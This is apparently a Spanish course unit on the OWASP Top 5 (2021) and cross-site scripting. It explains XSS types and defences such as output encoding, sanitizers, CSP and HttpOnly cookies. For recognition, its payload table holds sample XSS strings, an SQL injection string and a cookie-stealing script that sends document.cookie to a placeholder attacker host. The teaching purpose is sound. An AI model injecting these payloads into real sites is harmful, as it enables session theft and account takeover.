## Vulnerabilidades web: el Top 5 de OWASP y el XSS

Una **vulnerabilidad** es un fallo o debilidad (de diseño, de código o de
configuración) que permite usar la aplicación para algo distinto de su fin.
La fundación **OWASP** (*Open Worldwide Application Security Project*),
organización sin ánimo de lucro, no evalúa ni certifica software: publica
guías, herramientas y listas de **riesgos**, como el Top 10 que viste en la
unidad anterior. El material de esta unidad se centra en sus cinco primeros
riesgos (edición de 2021), que concentran la mayoría de los ataques diarios.

### Los cinco primeros riesgos (Top 10 de 2021)

| | Riesgo | Cómo se ve en una banca en línea | Contramedida principal |
|:--|:--|:--|:--|
| A01 | **Pérdida del control de acceso** (*Broken Access Control*) | `GET /cuentas/1002/movimientos` con la sesión del cliente de la 1001 | Autorizar en el servidor en cada petición, por rol y por propiedad del recurso; denegar por defecto |
| A02 | **Fallos criptográficos** (*Cryptographic Failures*) | Contraseñas guardadas con MD5, datos de tarjetas sin cifrar, HTTP en el formulario de acceso | TLS en todo, HSTS, KDF lentas con sal para contraseñas, no guardar lo que no se necesita |
| A03 | **Inyección** (*Injection*) — incluye el XSS desde 2021 | Búsqueda de movimientos con `' OR '1'='1`; comentario con `<script>` | Consultas parametrizadas, codificar la salida, validar |
| A04 | **Diseño inseguro** (*Insecure Design*) | Recuperar la contraseña con una «pregunta secreta» cuya respuesta está en redes sociales | Modelado de amenazas, patrones seguros, casos de abuso desde el diseño |
| A05 | **Configuración de seguridad defectuosa** (*Security Misconfiguration*) | Listado de directorios, modo depuración, cabeceras de seguridad ausentes, cuenta `admin/admin` | Bastionado repetible, configuración mínima, revisión automática |

> **Actualización.** En la edición de **2025** el control de acceso sigue el
> primero, la configuración defectuosa sube al A02, los fallos de la cadena
> de suministro del software ocupan el A03 y la inyección baja al A05. El
> examen de la unidad pregunta por la lista de 2021: el «Top 1» es la
> **pérdida del control de acceso** en las dos.

### XSS: *Cross-Site Scripting*

El XSS ocurre cuando una aplicación incluye en su página datos controlados
por un atacante **sin codificarlos**, y el navegador de la víctima los
interpreta como código (HTML o JavaScript) **en el origen de la aplicación**.
Ese script puede hacer todo lo que haría la página: leer el DOM, enviar
peticiones con la sesión de la víctima, cambiar lo que ve o leer cookies que
no sean `HttpOnly`.

| Tipo | Dónde está la carga | Persistencia | Ejemplo |
|:--|:--|:--|:--|
| **Reflejado** | En la petición (parámetro de la URL o del formulario) que el servidor «refleja» en la respuesta | Temporal: solo afecta a quien abre ese enlace manipulado | `buscar?q=<script>…</script>` enviado por correo |
| **Almacenado** (persistente) | Guardado en el servidor (base de datos: comentarios, perfil, libro de firmas) y servido a **todos** los que ven la página | **Permanente** hasta que se borra | Un mensaje en un foro con un script |
| **Basado en el DOM** | El JavaScript de la propia página mete datos de la URL (`location.hash`) en el DOM con `innerHTML`/`eval` | Temporal; el servidor puede no verlo nunca | `#<img src=x onerror=…>` |

El XSS almacenado es el más peligroso: no hace falta engañar a cada víctima,
basta con que visite la página. Es el de la tarea de la unidad.

#### Cargas típicas (para reconocerlas)

| Objetivo | Carga |
|:--|:--|
| Demostrar la ejecución | `<script>alert('XSS')</script>` |
| Sin etiqueta `script` | `<img src=x onerror="alert(1)">`, `<svg onload=alert(1)>` |
| Redirigir a otra web | `<script>location='https://ejemplo.org'</script>` o `<meta http-equiv="refresh" content="0;url=https://ejemplo.org">` |
| Robar la cookie | `<script>new Image().src='http://atacante:8080/?c='+encodeURIComponent(document.cookie)</script>` |
| Romper un atributo | `" autofocus onfocus="alert(1)` dentro de `value="…"` |

El robo de cookie solo funciona si la cookie de sesión **no** es `HttpOnly`;
aun así, el script puede hacer peticiones en nombre de la víctima mientras
ella tiene la página abierta. Por eso `HttpOnly` mitiga, pero **no** corrige
el XSS.

#### XSS frente a inyección SQL

| | XSS | Inyección SQL |
|:--|:--|:--|
| Lado | Cliente (navegador de la víctima) | Servidor (base de datos) |
| Lenguaje inyectado | HTML/JavaScript | SQL |
| Víctima | Los usuarios de la aplicación | La aplicación y sus datos |
| Defensa principal | **Codificar la salida** según el contexto + CSP | **Consultas parametrizadas** |

#### Cómo se corrige

1. **Codificar la salida según el contexto** donde va el dato: en HTML,
   `<` → `&lt;`, `>` → `&gt;`, `&` → `&amp;`, `"` → `&quot;`, `'` → `&#x27;`.
   En Python, `html.escape(texto, quote=True)`; en PHP,
   `htmlspecialchars($t, ENT_QUOTES, 'UTF-8')`. Los motores de plantillas
   (Jinja2, Twig) lo hacen por defecto: no desactives el autoescape.
2. **Validar la entrada** (longitud, formato) como capa adicional, nunca como
   sustituto.
3. En JavaScript, usar `textContent` en lugar de `innerHTML`; evitar `eval`.
4. Si hay que permitir HTML (un editor de texto enriquecido), pasar el
   contenido por un **sanitizador** probado (DOMPurify, bleach), no por una
   expresión regular propia.
5. Añadir **defensa en profundidad**: CSP sin `'unsafe-inline'` (impide que
   el script inyectado se ejecute aunque exista el fallo) y cookies
   `HttpOnly`.

En DVWA, el nivel **Low** del XSS almacenado solo prepara los datos para la
consulta SQL (`mysqli_real_escape_string`, que evita la inyección SQL pero no
el XSS) y muestra el mensaje tal cual. El nivel **Impossible** comprueba un
token anti-CSRF, aplica `htmlspecialchars()` al nombre y al mensaje y guarda
con una consulta preparada (PDO). Es un buen ejemplo de que cada control
protege de una cosa: escapar para SQL no protege el HTML.

**¿Se puede evitar el XSS solo en el navegador?** No. Las protecciones del
navegador (CSP, cookies `HttpOnly`, el antiguo filtro XSS ya retirado de
los navegadores) **reducen el impacto**, pero dependen de que el servidor las
envíe y de que el navegador las aplique; el fallo está en que el servidor
devuelve datos sin codificar, y se corrige en el servidor.
